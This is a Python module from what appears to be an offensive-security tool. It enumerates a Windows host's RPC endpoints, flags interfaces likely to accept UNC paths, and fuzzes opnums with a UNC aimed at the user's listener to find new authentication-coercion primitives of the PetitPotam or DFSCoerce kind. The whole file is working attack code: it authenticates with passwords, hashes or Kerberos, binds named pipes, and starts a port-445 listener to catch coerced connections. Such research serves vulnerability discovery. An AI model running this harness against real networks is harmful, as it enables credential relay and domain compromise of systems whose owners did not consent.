"""research — RPC interface enumeration and novel-primitive discovery.

Three subcommands:

  research dump     Full EPM dump: every interface registered on the target,
                    with UUID, version, transport, endpoint, and annotation.
                    Cross-referenced against the impel vector DB and impacket's
                    KNOWN_UUIDS so defenders and researchers can identify
                    unfamiliar surfaces quickly.

  research flag     Dump + heuristic triage: surfaces interfaces likely to
                    accept path/UNC parameters based on annotation keywords,
                    named-pipe endpoints, and similarity to known-coercible
                    families. Produces a ranked candidate list for manual
                    investigation or probe.

  research probe    Novel-primitive discovery harness. Binds a user-specified
                    interface and fires a parameterised call (with a UNC pointing
                    at your listener) across an opnum range.  Logs which opnums
                    produce a connectback -- the workflow that found PetitPotam,
                    DFSCoerce, and ShadowCoerce.

All output follows the impel convention: human output to stderr (rich), machine
output (--json) to stdout.
"""
from __future__ import annotations

import socket
import struct
import time
from dataclasses import dataclass, field
from typing import Any

from impacket.dcerpc.v5 import epm, transport
from impacket.dcerpc.v5.epm import (
    hept_lookup,
    FLOOR_NBNP_IDENTIFIER,
    FLOOR_MSNP_IDENTIFIER,
    FLOOR_TCPPORT_IDENTIFIER,
    FLOOR_HTTP_IDENTIFIER,
    KNOWN_UUIDS,
    bin_to_string,
)
from impacket.dcerpc.v5.ndr import NDRCALL
from impacket.dcerpc.v5.dtypes import WSTR, ULONG
from impacket.dcerpc.v5.rpcrt import DCERPCException
from impacket.uuid import uuidtup_to_bin

from .vectors import VECTORS


# ---------------------------------------------------------------------------
# UUID knowledge base: map lowercase UUID -> display name
# ---------------------------------------------------------------------------

# Our own coercion vectors, keyed by lowercase UUID
_COERCION_UUIDS: dict[str, str] = {
    v.filter_uuid: f"{v.key} ({v.family})" for v in VECTORS
}

# KNOWN_UUIDS is keyed by raw bytes; convert to lowercase hex strings
_KNOWN_HEX: dict[str, str] = {}
for raw, name in KNOWN_UUIDS.items():
    try:
        # Each key is 18 bytes: 16 UUID + 2 version bytes
        uuid_str = bin_to_string(raw[:16]).lower()
        _KNOWN_HEX[uuid_str] = name.decode(errors="replace") if isinstance(name, bytes) else name
    except Exception:
        pass

# Keywords in interface annotations that suggest path/UNC processing
_PATH_KEYWORDS = frozenset({
    "file", "path", "share", "unc", "backup", "shadow", "vss", "search",
    "index", "log", "event", "print", "spool", "dfs", "namespace", "repl",
    "sync", "copy", "restore", "transfer", "catalog", "store",
})


# ---------------------------------------------------------------------------
# EPM entry parsing
# ---------------------------------------------------------------------------

@dataclass
class RPCEndpoint:
    """One registered RPC interface as reported by the endpoint mapper."""
    uuid: str                     # lowercase with dashes
    version: str                  # "major.minor"
    annotation: str               # human name from EPM
    protocol: str                 # "ncacn_np" | "ncacn_ip_tcp" | "ncalrpc" | "?"
    endpoint: str                 # pipe name or port number
    known_as: str = ""            # from our DB or KNOWN_UUIDS
    is_coercion_vector: bool = False
    is_known_ms: bool = False

    def to_dict(self) -> dict[str, Any]:
        return {
            "uuid": self.uuid,
            "version": self.version,
            "annotation": self.annotation,
            "protocol": self.protocol,
            "endpoint": self.endpoint,
            "known_as": self.known_as,
            "is_coercion_vector": self.is_coercion_vector,
            "is_known_ms": self.is_known_ms,
        }


def _parse_floor_transport(floors: list) -> tuple[str, str]:
    """Return (protocol, endpoint) from tower floors 2+."""
    for floor in floors[2:]:
        try:
            proto_byte = floor["ProtocolData"][0]
        except (IndexError, KeyError, TypeError):
            continue

        if proto_byte == FLOOR_NBNP_IDENTIFIER:
            # ncacn_np: RelatedData is the pipe name bytes
            try:
                raw = bytes(floor["RelatedData"])
                name = raw.rstrip(b"\x00").decode("utf-8", errors="replace")
                return "ncacn_np", name or "\\pipe\\?"
            except Exception:
                return "ncacn_np", "\\pipe\\?"

        elif proto_byte == FLOOR_TCPPORT_IDENTIFIER:
            try:
                port = struct.unpack(">H", bytes(floor["RelatedData"])[:2])[0]
                return "ncacn_ip_tcp", str(port)
            except Exception:
                return "ncacn_ip_tcp", "?"

        elif proto_byte == FLOOR_HTTP_IDENTIFIER:
            try:
                port = struct.unpack(">H", bytes(floor["RelatedData"])[:2])[0]
                return "ncacn_http", str(port)
            except Exception:
                return "ncacn_http", "?"

        elif proto_byte == FLOOR_MSNP_IDENTIFIER:
            try:
                raw = bytes(floor["RelatedData"])
                name = raw.rstrip(b"\x00").decode("utf-8", errors="replace")
                return "ncalrpc", name or "lrpc"
            except Exception:
                return "ncalrpc", "lrpc"

    return "?", "?"


def _parse_entry(entry: dict) -> RPCEndpoint | None:
    """Convert one hept_lookup entry into an RPCEndpoint."""
    try:
        tower = entry["tower"]
        floors = tower["Floors"]
        if not floors:
            return None

        iface_floor = floors[0]
        uuid_str = bin_to_string(bytes(iface_floor["InterfaceUUID"])).lower()
        major = iface_floor["MajorVersion"]
        minor = iface_floor["MinorVersion"]
        version = f"{major}.{minor}"

        annotation = entry.get("annotation", b"")
        if isinstance(annotation, (bytes, bytearray)):
            annotation = annotation.rstrip(b"\x00").decode("utf-8", errors="replace")

        protocol, endpoint = _parse_floor_transport(floors)

        known_as = _COERCION_UUIDS.get(uuid_str) or _KNOWN_HEX.get(uuid_str, "")
        is_coercion = uuid_str in _COERCION_UUIDS
        is_known = bool(known_as) and not is_coercion

        return RPCEndpoint(
            uuid=uuid_str,
            version=version,
            annotation=annotation,
            protocol=protocol,
            endpoint=endpoint,
            known_as=known_as,
            is_coercion_vector=is_coercion,
            is_known_ms=is_known,
        )
    except Exception:
        return None


def dump_epm(target: str, timeout: int = 5) -> tuple[list[RPCEndpoint], str]:
    """Return (endpoints, error). error is '' on success."""
    try:
        entries = hept_lookup(target)
    except Exception as exc:
        return [], f"EPM unreachable: {exc}"

    seen: set[tuple[str, str, str]] = set()
    results: list[RPCEndpoint] = []
    for entry in entries:
        ep = _parse_entry(entry)
        if ep is None:
            continue
        key = (ep.uuid, ep.protocol, ep.endpoint)
        if key in seen:
            continue
        seen.add(key)
        results.append(ep)

    results.sort(key=lambda e: (not e.is_coercion_vector, not e.is_known_ms, e.uuid))
    return results, ""


# ---------------------------------------------------------------------------
# Candidate flagging heuristics
# ---------------------------------------------------------------------------

@dataclass
class Candidate:
    """An interface flagged as worth investigating for coercion primitives."""
    endpoint: RPCEndpoint
    reasons: list[str] = field(default_factory=list)
    priority: int = 0             # higher = more interesting

    def to_dict(self) -> dict[str, Any]:
        return {
            "uuid": self.endpoint.uuid,
            "version": self.endpoint.version,
            "annotation": self.endpoint.annotation,
            "protocol": self.endpoint.protocol,
            "pipe": self.endpoint.endpoint,
            "known_as": self.endpoint.known_as,
            "reasons": self.reasons,
            "priority": self.priority,
        }


def flag_candidates(endpoints: list[RPCEndpoint]) -> list[Candidate]:
    """Apply heuristics to surface interfaces likely to be coercion-capable."""
    candidates: list[Candidate] = []

    for ep in endpoints:
        reasons: list[str] = []
        priority = 0

        # Already a known coercion vector
        if ep.is_coercion_vector:
            reasons.append(f"known coercion vector: {ep.known_as}")
            priority += 100

        # Named pipe endpoint -- much more accessible than TCP-only
        if ep.protocol == "ncacn_np":
            reasons.append("named-pipe endpoint (accessible via SMB IPC$)")
            priority += 20

        # Annotation keyword match
        ann_lower = (ep.annotation or "").lower()
        matched_kw = [kw for kw in _PATH_KEYWORDS if kw in ann_lower]
        if matched_kw:
            reasons.append(f"annotation keyword match: {', '.join(matched_kw)}")
            priority += 10 * len(matched_kw)

        # Unknown interface on a named pipe -- highest research value
        if not ep.known_as and ep.protocol == "ncacn_np":
            reasons.append("unknown interface on named pipe -- novel primitive candidate")
            priority += 30

        # Unknown interface entirely
        if not ep.known_as and not reasons:
            reasons.append("unrecognised interface UUID")
            priority += 5

        if reasons:
            candidates.append(Candidate(endpoint=ep, reasons=reasons, priority=priority))

    # Sort by priority descending; skip pure known-MS entries with no other flags
    candidates.sort(key=lambda c: -c.priority)
    return candidates


# ---------------------------------------------------------------------------
# Novel-primitive probe harness
# ---------------------------------------------------------------------------

# Minimal probe: fire opnum with a WSTR UNC as first parameter.
# Most coercion-capable methods accept a path-like string as their first or
# second parameter. We try three common signatures and stop on the first that
# doesn't fail at the NDR marshalling layer.

class _ProbeCall1(NDRCALL):
    """Single WSTR parameter."""
    structure = (("Param0", WSTR),)

class _ProbeCall1Response(NDRCALL):
    structure = ()

class _ProbeCall2(NDRCALL):
    """WSTR + DWORD."""
    structure = (("Param0", WSTR), ("Param1", ULONG))

class _ProbeCall2Response(NDRCALL):
    structure = ()

class _ProbeCall3(NDRCALL):
    """DWORD + WSTR."""
    structure = (("Param0", ULONG), ("Param1", WSTR))

class _ProbeCall3Response(NDRCALL):
    structure = ()

class DCERPCSessionError(DCERPCException):
    pass


def _probe_opnum(
    dce,
    opnum: int,
    uuid_bin: bytes,
    unc: str,
    listener_ip: str,
    since: float,
    wait: float,
    cb_listener,
) -> dict[str, Any]:
    """Fire one opnum with UNC parameter; return result dict."""
    result: dict[str, Any] = {
        "opnum": opnum,
        "fired": False,
        "coerced": False,
        "detail": "",
    }

    for cls in (_ProbeCall1, _ProbeCall2, _ProbeCall3):
        req = cls()
        req.opnum = opnum
        try:
            if "Param0" in dict(cls.structure):
                if cls.structure[0][0] == "Param0" and cls.structure[0][1] == WSTR:
                    req["Param0"] = unc + "\x00"
                    if len(cls.structure) > 1 and cls.structure[1][1] == ULONG:
                        req["Param1"] = 0
                elif cls.structure[0][1] == ULONG:
                    req["Param0"] = 0
                    req["Param1"] = unc + "\x00"
        except Exception:
            continue

        try:
            dce.request(req)
            result["fired"] = True
            result["detail"] = "no error"
            break
        except DCERPCException as exc:
            result["fired"] = True
            result["detail"] = str(exc)[:80]
            break
        except Exception as exc:
            # NDR marshalling failure -- try next signature
            result["detail"] = f"marshal: {exc}"
            continue

    # Skip connectback wait for responses that definitively preclude coercion:
    # access_denied = server rejected before processing params (no outbound auth)
    # procnum_out_of_range = opnum doesn't exist on this interface
    _no_wait = ("access_denied", "procnum_out_of_range", "rpc_s_procnum_out_of_range")
    skip_wait = any(s in result.get("detail", "").lower() for s in _no_wait)

    if result["fired"] and cb_listener is not None and not skip_wait:
        hits = cb_listener.wait_for(listener_ip, since, wait)
        result["coerced"] = bool(hits)
        if hits:
            result["detail"] += f" | connectback: {hits[0].src_ip}:{hits[0].src_port}/{hits[0].proto}"

    return result


def probe_interface(
    target: str,
    uuid_str: str,
    version: str,
    pipe: str,
    opnum_range: tuple[int, int],
    creds,
    listener_ip: str,
    wait: float = 6.0,
    external: bool = False,
) -> tuple[list[dict], str]:
    """Probe an interface across an opnum range for coercion capability.

    Returns (results_list, error).  Each result has:
      opnum, fired, coerced, detail
    """
    from .triggers import build_unc
    from .listener import ConnectbackListener

    major, minor = (version.split(".") + ["0"])[:2]
    try:
        uuid_tup = (uuid_str.upper(), f"{major}.{minor}")
        uuid_bin = uuidtup_to_bin(uuid_tup)
    except Exception as exc:
        return [], f"invalid UUID/version: {exc}"

    unc = build_unc(listener_ip, False, 80, "impel_probe")

    binding = rf"ncacn_np:{target}[\pipe\{pipe}]"
    try:
        rpctransport = transport.DCERPCTransportFactory(binding)
        rpctransport.set_connect_timeout(creds.timeout)
        if hasattr(rpctransport, "set_credentials"):
            rpctransport.set_credentials(
                creds.username, creds.password, creds.domain,
                creds.lmhash, creds.nthash, creds.aes_key,
            )
        if creds.kerberos and hasattr(rpctransport, "set_kerberos"):
            rpctransport.set_kerberos(True, creds.kdc_host)
        dce = rpctransport.get_dce_rpc()
        dce.connect()
        dce.bind(uuid_bin)
    except Exception as exc:
        return [], f"bind failed: {exc}"

    cb = None
    if not external:
        cb = ConnectbackListener("0.0.0.0", 445)
        try:
            cb.start()
        except Exception:
            cb = None  # fall back to external mode gracefully

    def _make_dce():
        """Fresh bind for each opnum -- server disconnects pipe after error."""
        rt = transport.DCERPCTransportFactory(binding)
        rt.set_connect_timeout(creds.timeout)
        if hasattr(rt, "set_credentials"):
            rt.set_credentials(creds.username, creds.password, creds.domain,
                               creds.lmhash, creds.nthash, creds.aes_key)
        if creds.kerberos and hasattr(rt, "set_kerberos"):
            rt.set_kerberos(True, creds.kdc_host)
        d = rt.get_dce_rpc()
        d.connect()
        d.bind(uuid_bin)
        return d

    results: list[dict] = []
    try:
        for opnum in range(opnum_range[0], opnum_range[1] + 1):
            # Rebind per opnum: many servers disconnect the pipe after any
            # error response, leaving the connection in PIPE_DISCONNECTED state.
            # A fresh bind ensures every opnum gets a clean transport.
            try:
                dce = _make_dce()
            except Exception as exc:
                results.append({"opnum": opnum, "fired": False,
                                 "coerced": False, "detail": f"rebind: {exc}"})
                continue
            since = time.time()
            result = _probe_opnum(dce, opnum, uuid_bin, unc,
                                  listener_ip, since, wait, cb)
            results.append(result)
            try:
                dce.disconnect()
            except Exception:
                pass
    finally:
        if cb:
            cb.stop()

    return results, ""
